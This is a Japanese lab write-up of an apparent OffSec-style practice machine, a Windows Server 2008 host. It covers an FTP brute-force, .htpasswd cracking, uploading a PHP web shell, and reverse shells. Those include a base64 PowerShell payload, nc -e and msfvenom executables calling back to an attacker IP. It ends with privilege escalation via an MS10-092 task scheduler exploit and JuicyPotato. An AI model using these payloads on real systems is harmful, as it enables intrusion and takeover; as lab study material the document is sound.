## 調査

### ポートスキャン

```bash
└─$ rustscan -a $R -- -sV -Pn -sC -n -T4 --open

PORT     STATE SERVICE       REASON          VERSION
21/tcp   open  ftp           syn-ack ttl 125 zFTPServer 6.0 build 2011-10-17
242/tcp  open  http          syn-ack ttl 125 Apache httpd 2.2.21 ((Win32) PHP/5.3.8)
3145/tcp open  zftp-admin    syn-ack ttl 125 zFTPServer admin
3389/tcp open  ms-wbt-server syn-ack ttl 125 Microsoft Terminal Service
```

### hydra

`admin` `admin` でヒット

```bash
└─$ hydra -l admin -P /usr/share/wordlists/rockyou.txt ftp://$R -f       
Hydra v9.6 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal pur
poses (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-08-10 14:00:58
[DATA] max 16 tasks per 1 server, overall 16 tasks, 14344399 login tries (l:1/p:14344399), ~896525 tries per task
[DATA] attacking ftp://192.168.130.46:21/
[STATUS] 785.00 tries/min, 785 tries in 00:01h, 14343614 to do in 304:33h, 16 active
[STATUS] 779.67 tries/min, 2339 tries in 00:03h, 14342060 to do in 306:36h, 16 active
[STATUS] 777.29 tries/min, 5441 tries in 00:07h, 14338958 to do in 307:28h, 16 active
[STATUS] 775.20 tries/min, 11628 tries in 00:15h, 14332771 to do in 308:10h, 16 active
[21][ftp] host: 192.168.130.46   login: admin   password: admin
[STATUS] attack finished for 192.168.130.46 (valid pair found)
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-08-10 14:26:35
```
                                                                                                                                          

### ftpから.htpasswdをダウンロード

クレデンシャルは、`offsec` `elite`

```bash
└─$ john --wordlist=/usr/share/wordlists/rockyou.txt --fork=14 .htpasswd 
Warning: detected hash type "md5crypt", but the string is also recognized as "md5crypt-long"
Use the "--format=md5crypt-long" option to force loading these as that type instead
Using default input encoding: UTF-8
Loaded 1 password hash (md5crypt, crypt(3) $1$ (and variants) [MD5 256/256 AVX2 8x3])
Node numbers 1-14 of 14 (fork)
Press 'q' or Ctrl-C to abort, almost any other key for status
elite            (offsec)     
```

### ftpにadminで、php（リバースシェル）をアップロードして接続

d.phpを作成してftpでアップして、コマンドを実行してみた。


```php
<?php
/*
 * http://$R?cmd=whoami
 */
$cmd = $_GET['cmd'];
$result = system($cmd);

echo "<pre>";
echo $cmd;
echo "</pre>";

?>
```

`powershell_reverse_payload.txt` を作成。

```
cat powershell_reverse_payload.txt | iconv -t UTF-16LE | base64 -w 0
curl -G http://$R:242/d.php -u offsec:elite --data-urlencode "cmd=powershell -nop -w hidden -enc JABpAHAAIAA9ACAAJwAxADkAMgAuADEANgA4AC4ANAA1AC4AMgAzADMAJwA7AAoAJABwAG8AcgB0ACAAPQAgADQANAA0ADQAOwAKAAoAJABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACQAaQBwACwAJABwAG8AcgB0ACkAOwAKACQAcwB0AHIAZQBhAG0AIAA9ACAAJABjAGwAaQBlAG4AdAAuAEcAZQB0AFMAdAByAGUAYQBtACgAKQA7AAoAWwBiAHkAdABlAFsAXQBdACQAYgB5AHQAZQBzACAAPQAgADAALgAuADYANQA1ADMANQB8ACUAewAwAH0AOwAKAHcAaABpAGwAZQAoACgAJABpACAAPQAgACQAcwB0AHIAZQBhAG0ALgBSAGUAYQBkACgAJABiAHkAdABlAHMALAAgADAALAAgACQAYgB5AHQAZQBzAC4ATABlAG4AZwB0AGgAKQApACAALQBuAGUAIAAwACkAewAKACAAIAAkAGQAYQB0AGEAIAA9ACAAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAALQBUAHkAcABlAE4AYQBtAGUAIABTAHkAcwB0AGUAbQAuAFQAZQB4AHQALgBBAFMAQwBJAEkARQBuAGMAbwBkAGkAbgBnACkALgBHAGUAdABTAHQAcgBpAG4AZwAoACQAYgB5AHQAZQBzACwAMAAsACAAJABpACkAOwAKACAAIAAkAHMAZQBuAGQAYgBhAGMAawAgAD0AIAAoAGkAZQB4ACAAJABkAGEAdABhACAAMgA+ACYAMQAgAHwAIABPAHUAdAAtAFMAdAByAGkAbgBnACAAKQA7AAoAIAAgACQAcwBlAG4AZABiAGEAYwBrADIAIAA9ACAAJABzAGUAbgBkAGIAYQBjAGsAIAArACAAJwBQAFMAIAAnACAAKwAgACgAcAB3AGQAKQAuAFAAYQB0AGgAIAArACAAJwA+ACAAJwA7AAoAIAAgACQAcwBlAG4AZABiAHkAdABlACAAPQAgACgAWwB0AGUAeAB0AC4AZQBuAGMAbwBkAGkAbgBnAF0AOgA6AEEAUwBDAEkASQApAC4ARwBlAHQAQgB5AHQAZQBzACgAJABzAGUAbgBkAGIAYQBjAGsAMgApADsACgAgACAAJABzAHQAcgBlAGEAbQAuAFcAcgBpAHQAZQAoACQAcwBlAG4AZABiAHkAdABlACwAMAAsACQAcwBlAG4AZABiAHkAdABlAC4ATABlAG4AZwB0AGgAKQA7AAoAIAAgACQAcwB0AHIAZQBhAG0ALgBGAGwAdQBzAGgAKAApADsACgB9ADsACgAkAGMAbABpAGUAbgB0AC4AQwBsAG8AcwBlACgAKQAKAA=="
```

だが、失敗。powershellが動くか確認。エラーが出るので、そもそもpowershell狙いはダメ見たい。

```
└─$ curl -G "http://$R:242/d.php" -u offsec:elite --data-urlencode "cmd=powershell -c whoami 2>&1"
'powershell' is not recognized as an internal or external command,
operable program or batch file.
<pre>powershell -c whoami 2>&1</pre>                                                                                                      
```

powershellがあるか確認

```bash
curl -u "offsec:elite" "http://$R:242/d.php?cmd=dir%20/b%20C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe%202%3E%261"
```

思考を整理。phpファイルの実行はできる。

nc実行（失敗）github上のやつ
x86と、x64の両方を試すが、失敗（外部ライブラリ依存）

```bash
curl -u "offsec:elite" "http://$R:242/d.php?cmd=C:\wamp\www\nc64.exe%20192.168.45.165%204444%20-e%20cmd.exe"
curl -u "offsec:elite" "http://$R:242/d.php?cmd=C:\wamp\www\nc.exe%20-h%202%3E%261"
curl -u "offsec:elite" "http://$R:242/d.php?cmd=C:\wamp\www\nc64.exe%20-h%202%3E%261"
```

kaliの4444に接続させるx86用のペイロード作成（成功）
ペイロードは、ftpでアップ。

```bash
msfvenom -p windows/shell_reverse_tcp LHOST=192.168.45.165 LPORT=4444 -f exe -o shell.exe
curl -u "offsec:elite" "http://$R:242/d.php?cmd=C:\wamp\www\shell.exe"
```

WinPEASの実行
winpeasは、exeだと.NETバージョン依存で動かないので、.batで動かした

```bash
wget https://github.com/peass-ng/PEASS-ng/releases/download/20260824-c1d29dcd/winPEAS.bat
.\winPEAS.bat > C:\wamp\www\peas.txt 2>&1 # リモートwindow上で
```

ftpで、peas.txtをダウンロードして解析

```bash
# peasの結果を色付きで見る場合
less -R peas.txt TODO: ors
```

# 以下で、winを徹底調査

## サードパーティーサービス

```bat
wmic service get name,displayname,pathname,startmode | findstr /i /v "C:\Windows\\"

DisplayName Name        PathName                                                      StartMode  
wampapache  wampapache  "c:\wamp\bin\apache\apache2.2.21\bin\httpd.exe" -k runservice Auto       
wampmysqld  wampmysqld  c:\wamp\bin\mysql\mysql5.5.16\bin\mysqld.exe wampmysqld       Auto       
zFTPServer  zFTPSvc     C:\Program Files\zFTPServer\zFTPServer.exe /service           Auto
```

**考察**
- wampmysqldと、zFTPSvcが、""なし。
- zFTPSvcのパスには空白が含まれている。
- C:に書き込み権限があるか確認。

```bat
icacls C:\
```

```bat
:: zftpsvcには、起動や停止権限なし
sc sdshow zftpsvc
CC LC SW LO CR RC

:: mysqldにも、起動や停止権限なし
sc sdshow wampmysqld
CC LC SW LO CR RC
```

### タスク系の確認

```bat
schtasks /query /fo TABLE /nh | findstr /i /v "Microsoft\Windows"
schtasks /query /fo LIST | findstr /i /v "Microsoft\Windows"
```

```bat
dir "C:\Windows\Tasks" /s /b
C:\Windows\Tasks\SCHEDLGU.TXT
```

schtasksでは、権限上表示されないタスクの警告が混ざっているので、直接ホルダ権限を確認
Authenticated Usersで書き込み権限がある。

```bat
icacls "C:\Windows\System32\Tasks"                               
C:\Windows\System32\Tasks BUILTIN\Administrators:(CI)(F)                       
                          BUILTIN\Administrators:(OI)(R,W,D,WDAC,WO)           
                          NT AUTHORITY\SYSTEM:(CI)(F)                          
                          NT AUTHORITY\SYSTEM:(OI)(R,W,D,WDAC,WO)              
                          NT AUTHORITY\Authenticated Users:(CI)(W,Rc)          
                          NT AUTHORITY\NETWORK SERVICE:(CI)(W,Rc)              
                          NT AUTHORITY\LOCAL SERVICE:(CI)(W,Rc)                
                          CREATOR OWNER:(OI)(CI)(IO)(F)                        
```

自分でのタスクの作成は成功

```bat
schtasks /create /tn "test_apache" /tr "cmd /c whoami > C:\wamp\www\ttest.txt" /sc once /st 23:59
schtasks /query /tn "test_apache" /fo LIST /v
schtasks /run /tn "test_apache"
```

systemユーザーでのタスク作成は失敗

```bat
schtasks /create /tn "test_system" /tr "cmd /c whoami > C:\wamp\www\ttest2.txt" /sc once /st 23:59 /ru SYSTEM
schtasks /create /tn "test_system" /tr "cmd /c whoami > C:\wamp\www\ttest2.txt" /sc once /st 23:59 /ru SYSTEM
ERROR: Access is denied.
```

### パッチが全く適応されていなかったりするので、既知の脆弱性を調査

```bat
systeminfo

OS Name:                   Microsoftr Windows Serverr 2008 Standard 
OS Version:                6.0.6001 Service Pack 1 Build 6001
Hotfix(s):                 N/A ::パッチ未適応
```

- searchsploit

```bash
└─$   searchsploit -t windows server 2008 privilege escalation
-------------------------------------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                                                          |  Path
-------------------------------------------------------------------------------------------------------- ---------------------------------
ViRobot Desktop 5.5 and Server 3.5 < 2008.8.1.1 - Local Privilege Escalation                            | windows/local/15764.txt
-------------------------------------------------------------------------------------------------------- ---------------------------------
                                                                                                                                          
└─$   searchsploit -t windows 2008 local privilege
-------------------------------------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                                                          |  Path
-------------------------------------------------------------------------------------------------------- ---------------------------------
Microsoft Windows 7 < 10 / 2008 < 2012 (x86/x64) - Local Privilege Escalation (MS16-032)                | windows/local/39809.cs
Microsoft Windows 7 < 10 / 2008 < 2012 (x86/x64) - Secondary Logon Handle Privilege Escalation (MS16-03 | windows/local/40107.rb
Microsoft Windows 7 < 10 / 2008 < 2012 R2 (x86/x64) - Local Privilege Escalation (MS16-032) (PowerShell | windows/local/39719.ps1
NProtect Anti-Virus 2007 < 2010.5.11.1 - Local Privilege Escalation                                     | windows/local/15762.txt
ViRobot Desktop 5.5 and Server 3.5 < 2008.8.1.1 - Local Privilege Escalation                            | windows/local/15764.txt
Zoho ManageEngine ADManager Plus 6.6 (Build < 6659) - Privilege Escalation                              | windows/local/46707.txt
-------------------------------------------------------------------------------------------------------- ---------------------------------
                                                                                                                                          
└─$   searchsploit -t windows 2008 escalation
-------------------------------------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                                                          |  Path
-------------------------------------------------------------------------------------------------------- ---------------------------------
Microsoft Windows 7 < 10 / 2008 < 2012 (x86/x64) - Local Privilege Escalation (MS16-032)                | windows/local/39809.cs
Microsoft Windows 7 < 10 / 2008 < 2012 (x86/x64) - Secondary Logon Handle Privilege Escalation (MS16-03 | windows/local/40107.rb
Microsoft Windows 7 < 10 / 2008 < 2012 R2 (x86/x64) - Local Privilege Escalation (MS16-032) (PowerShell | windows/local/39719.ps1
Microsoft Windows NT/2000/2003/2008/XP/Vista/7 - 'KiTrap0D' User Mode to Ring Escalation (MS10-015)     | windows/local/11199.txt
Microsoft Windows Vista/2008 - Thread Pool ACL Privilege Escalation                                     | windows/local/32893.txt
Microsoft Windows XP/Vista/2000/2003/2008 Kernel - Usermode Callback Privilege Escalation (MS08-025) (1 | windows/dos/31585.c
Microsoft Windows XP/Vista/2003/2008 - WMI Service Isolation Privilege Escalation                       | windows/local/32891.txt
NProtect Anti-Virus 2007 < 2010.5.11.1 - Local Privilege Escalation                                     | windows/local/15762.txt
ViRobot Desktop 5.5 and Server 3.5 < 2008.8.1.1 - Local Privilege Escalation                            | windows/local/15764.txt
Zoho ManageEngine ADManager Plus 6.6 (Build < 6659) - Privilege Escalation                              | windows/local/46707.txt
-------------------------------------------------------------------------------------------------------- ---------------------------------
```

なんだか、まとまらない。

- windows-exploit-suggerst系

systeminfoの結果を、win-sysinfo.txtに保存して、解析

```bash
wes.py ./win-sysinfo.txt --definitions /opt/wesng/definitions.zip -i "Privilege" -e > wes.txt

Date: 20101214
CVE: CVE-2010-3338
KB: KB2305420
Title: Vulnerability in Task Scheduler Could Allow Elevation of Privilege
Affected product: Windows Server 2008 for 32-bit Systems
Affected component: 
Severity: Important
Impact: Elevation of Privilege
Exploits: https://exploit-db.com/exploits/19930, https://exploit-db.com/exploits/15589
```

`19930` と、`15589` がみつかった。

#TODO: ors
CVE: CVE-2010-3338
KB: MSの脆弱性の修正番号
  KB2305420 # Knowledge Base。MicrosoftがWindowsのパッチ（修正プログラム）毎に振る番号。
  => これで検索すると、MS（脆弱性にたどり着く）
Exploits: 19930, 15589

上記レポートにはないが、MS: MSの脆弱性番号（複数のCVEが含まれる場合有）
  MSの命名規則は MS[年]-[番号] なので、MS10-092 = 2010年の92番目のセキュリティ情報

TODO: ors
-t タイトル指定
-p exploitファイルのフルパス表示
-m <エクスプロイトID> ファイルをカレントディレクトリにコピー

他でもいろいろ調べ見る。

```bash
searchsploit -t ms10-092
searchsploit -t windows task scheduler privilege
```

webのexploit-dbで `2010-3338` で検索。`19930` と、`15589` の2つがヒット。
`19930` は、msfベースなので却下。 `15589` に絞る。


脱線するが、 上記で見つけた、`19930` のエクスプロイト（msf）が動作するのかをチェック。動作したら、生コードを書きなおす。
`19930` では何度もmsfで失敗。

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<KaliのIP> LPORT=5555 -f exe -o met.exe
```

`15589.wsf` をリモートホスト内で実行。

```bat
C:\wamp\www>cscript 15589.wsf
cscript 15589.wsf
Microsoft (R) Windows Script Host Version 5.7
Copyright (C) Microsoft Corporation. All rights reserved.

 Task Scheduler 0 day - Privilege Escalation 
 Should work on Vista/Win7/2008 x86/x64
 webDEViL - w3bd3vil [at] gmail [dot] com

Crc32 Original: 2ADE10E1
Crc32 Magic Bytes: 64FD020F
Crc32 Forged: 2ADE10E1

net user

User accounts for \\LIVDA

-------------------------------------------------------------------------------
Administrator            apache                   Guest                    
test123                  
The command completed successfully.
```

`test123` が作成されている。


`/cert:ignore` `/sec:rdp` をつけないとエラーになった。

```
xfreerdp3 /v:$R /u:test123 /p:test123 /cert:ignore /sec:rdp
```

RDPでログイン後、 cmdからは、Users\Administraotrにはアクセスできなかったが、エクスプローラー経由では、UACが出たが許可することでアクセスができた。


## SeImpersonate の権限が、apacheにあるので、potatoも試す。
- msfvenomで、$Lの6666用のペイロードを、shell2.exeという名前で作成し、ftpでアップ。
- apache権限のシェルから、juicypotatoを使用して、コマンドにshell2.exeを指定して実行。
- kaliの6666に、system権限でシェルがリバースされた。
